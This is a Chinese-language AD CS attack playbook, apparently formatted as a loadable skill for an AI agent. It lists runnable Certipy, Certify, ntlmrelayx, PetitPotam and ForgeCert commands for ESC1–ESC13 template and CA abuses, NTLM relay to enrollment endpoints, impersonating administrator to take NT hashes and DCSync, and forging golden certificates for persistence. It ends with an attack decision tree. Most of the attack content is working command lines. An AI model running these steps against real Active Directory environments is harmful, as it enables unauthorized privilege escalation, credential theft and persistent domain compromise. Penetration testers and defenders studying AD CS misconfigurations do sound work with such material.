---
name: active-directory-certificate-services
description: >-
  AD 证书服务攻击——针对配置错误的 AD CS，借 ESC1-ESC13 模板滥用提权。
category: system
layer: technique
tags: [technique, system, active, directory, certificate]
---

# 技能：AD CS 攻击剧本 — 专家指南

> **加载判据**：专家级 AD CS（Active Directory Certificate Services）攻击技术。

## 1. AD CS 架构概览

```
证书颁发机构（Certificate Authority，CA）
│
├── 企业 CA（与 AD 集成，基于模板颁发证书）
│   ├── 证书模板（定义谁可以注册、有哪些 EKU、主题设置）
│   ├── 注册端点：HTTP (certsrv)、RPC、DCOM
│   └── 在 AD 中发布：CN=Public Key Services,CN=Services,CN=Configuration
│
├── 模板关键设置：
│   ├── Subject Alternative Name (SAN)：证书代表谁
│   ├── Extended Key Usage (EKU)：证书允许做什么
│   ├── 注册权限：谁可以请求
│   └── 颁发要求：管理员审批、授权签名
│
└── 证书 → Kerberos 认证流程：
    用户出示证书 → PKINIT → KDC 验证 → 颁发 TGT
```## 2. 枚举

```bash
# Certipy（推荐——功能全面）
certipy find -u user@domain.com -p password -dc-ip DC_IP -stdout
certipy find -u user@domain.com -p password -dc-ip DC_IP -vulnerable -stdout

# Certify（在 Windows 上）
Certify.exe find
Certify.exe find /vulnerable
Certify.exe cas                    # 枚举 CA

# 手动 LDAP 查询模板
ldapsearch -H ldap://DC_IP -D "user@domain.com" -w password \
  -b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=com" \
  "(objectClass=pKICertificateTemplate)" cn msPKI-Certificate-Name-Flag pKIExtendedKeyUsage
```## 3. ESC1 — 注册者提供主题

**条件**：模板允许注册者指定 Subject Alternative Name (SAN) + 客户端认证 EKU + 低权限注册。

```bash
# Certipy
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template VulnTemplate -upn administrator@domain.com

# Certify（Windows）
Certify.exe request /ca:CA-NAME /template:VulnTemplate /altname:administrator

# 用证书进行认证
certipy auth -pfx administrator.pfx -dc-ip DC_IP
# → administrator 的 NT hash
```## 4. ESC2 — Any Purpose EKU

**条件**：模板具有 "Any Purpose" EKU 或没有 EKU（从属 CA 证书）+ 低权限注册。

```bash
# 与 ESC1 利用相同
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template AnyPurposeTemplate -upn administrator@domain.com
```## 5. ESC3 — 注册代理

**条件**：模板允许注册代理证书 + 另一个模板允许代表他人注册。

```bash
# 第 1 步：请求注册代理证书
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template EnrollmentAgent

# 第 2 步：用注册代理证书代表管理员请求
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template UserTemplate -on-behalf-of 'DOMAIN\administrator' -pfx enrollmentagent.pfx

# 认证
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```## 6. ESC4 — 模板 ACL 配置错误

**条件**：低权限用户对证书模板对象具有写权限。

```bash
# 修改模板使其成为 ESC1 漏洞条件
# 使用 Certipy：
certipy template -u user@domain.com -p password -template VulnTemplate \
  -save-old -dc-ip DC_IP

# 模板现在是 ESC1 → 按 ESC1 利用
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template VulnTemplate -upn administrator@domain.com

# 恢复原始模板（清理）
certipy template -u user@domain.com -p password -template VulnTemplate \
  -configuration old_config.json -dc-ip DC_IP
```## 7. ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2

**条件**：CA 启用了 `EDITF_ATTRIBUTESUBJECTALTNAME2` 标志 → 任何模板都变成 ESC1。

```bash
# 检查标志是否设置
certutil -config "CA_HOST\CA-NAME" -getreg policy\EditFlags

# 利用：请求任何带 SAN 的模板
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template User -upn administrator@domain.com
```## 8. ESC7 — CA Officer / Manager 权限

**条件**：用户对 CA 具有 ManageCA 或 ManageCertificates 权限。

```bash
# 有 ManageCA：启用 SubCA 模板（总是允许 SAN）
certipy ca -u user@domain.com -p password -ca CA-NAME -dc-ip DC_IP \
  -enable-template SubCA

# 用管理员 SAN 请求 SubCA 证书（会被拒绝——"pending"）
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -template SubCA -upn administrator@domain.com

# 有 ManageCertificates：批准待处理请求
certipy ca -u user@domain.com -p password -ca CA-NAME -dc-ip DC_IP \
  -issue-request REQUEST_ID

# 取回已颁发的证书
certipy req -u user@domain.com -p password -ca CA-NAME -target CA_HOST \
  -retrieve REQUEST_ID
```## 9. ESC8 — 针对 HTTP 注册的 NTLM relay

**条件**：CA 有 HTTP 注册端点（certsrv），且未强制 HTTPS。

```bash
# 设置到注册端点的 relay
ntlmrelayx.py -t http://CA_HOST/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# 强制 DC 认证（PetitPotam、PrinterBug 等）
PetitPotam.py RELAY_HOST DC01.domain.com

# DC 认证 → relay → 为 DC01$ 颁发证书
# 用证书认证
certipy auth -pfx dc01.pfx -dc-ip DC_IP
# → DC01$ hash → DCSync
```## 10. ESC9-ESC13 — 较新的发现

### ESC9：无安全扩展（StrongCertificateBindingEnforcement = 0/1）

当设置了 `CT_FLAG_NO_SECURITY_EXTENSION` 时，弱的证书映射允许冒充。

```bash
# 把受害者的 UPN 改成管理员，请求证书，再改回来
certipy shadow auto -u attacker@domain.com -p pass -account victim -dc-ip DC_IP
```

### ESC10：弱证书映射（基于注册表）

与 ESC9 类似，但利用 DC 上的 `CertificateMappingMethods` 注册表值。

### ESC11：针对 RPC 注册的 NTLM relay

把 NTLM relay 到 CA 的 RPC 接口（未设置 IF_ENFORCEENCRYPTICERTREQUEST）。

```bash
ntlmrelayx.py -t "rpc://CA_HOST" -rpc-mode ICPR -icpr-ca-name "CA-NAME" \
  -smb2support --adcs --template DomainController
```

### ESC13：OID 组链接（颁发策略）

模板的颁发策略 OID 链接到一个组 → 证书授予该组成员身份。

```bash
certipy req -u user@domain.com -p pass -ca CA-NAME -target CA_HOST \
  -template ESC13Template
# 证书授予链接组的成员身份
```## 11. 基于证书的持久化

### 黄金证书

拥有 CA 私钥 → 伪造任意证书。

```bash
# 提取 CA 私钥（需要 CA 服务器上的管理员权限）
certipy ca -backup -u admin@domain.com -p password -ca CA-NAME -target CA_HOST

# 为任意用户伪造证书
certipy forge -ca-pfx ca.pfx -upn administrator@domain.com -subject "CN=Administrator,CN=Users,DC=domain,DC=com"

# 用伪造的证书认证
certipy auth -pfx forged.pfx -dc-ip DC_IP
```

**持久化**：在 CA 证书过期或 CA 私钥轮换之前一直有效。

### ForgeCert（Windows）

```cmd
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword "pass" --Subject "CN=User" \
  --SubjectAltName "administrator@domain.com" --NewCertPath forged.pfx --NewCertPassword "pass"
```## 12. AD CS 攻击决策树

```
以 AD CS 为目标
│
├── 枚举：certipy find -vulnerable
│
├── 发现易受攻击的模板？
│   ├── 注册者可以设置 SAN + 客户端认证 EKU？
│   │   └── ESC1 → 用管理员 UPN 请求证书（§3）
│   ├── Any Purpose EKU？
│   │   └── ESC2 → 与 ESC1 相同（§4）
│   ├── 有注册代理模板？
│   │   └── ESC3 → 先注册为代理，再代表他人注册（§5）
│   └── 颁发策略中有 OID 组链接？
│       └── ESC13 → 请求证书以获得组成员身份（§10）
│
├── 对模板有写权限？
│   └── ESC4 → 把模板改成 ESC1 条件（§6）
│
├── CA 配置错误？
│   ├── EDITF_ATTRIBUTESUBJECTALTNAME2 标志？
│   │   └── ESC6 → 任何模板都变成 ESC1（§7）
│   ├── ManageCA / ManageCertificates 权限？
│   │   └── ESC7 → 启用 SubCA 模板，批准请求（§8）
│   └── HTTP 注册未强制 HTTPS？
│       └── ESC8 → 把 NTLM relay 到 certsrv（§9）
│
├── DC 上证书映射弱？
│   ├── StrongCertificateBindingEnforcement < 2？
│   │   └── ESC9 → UPN 操纵 + 证书请求（§10）
│   └── CertificateMappingMethods 配置错误？
│       └── ESC10 → 类似的 UPN 滥用（§10）
│
├── RPC 注册未加密？
│   └── ESC11 → 把 NTLM relay 到 RPC（§10）
│
└── 已经是 CA 管理员？
    └── 用黄金证书实现持久化（§11）
```
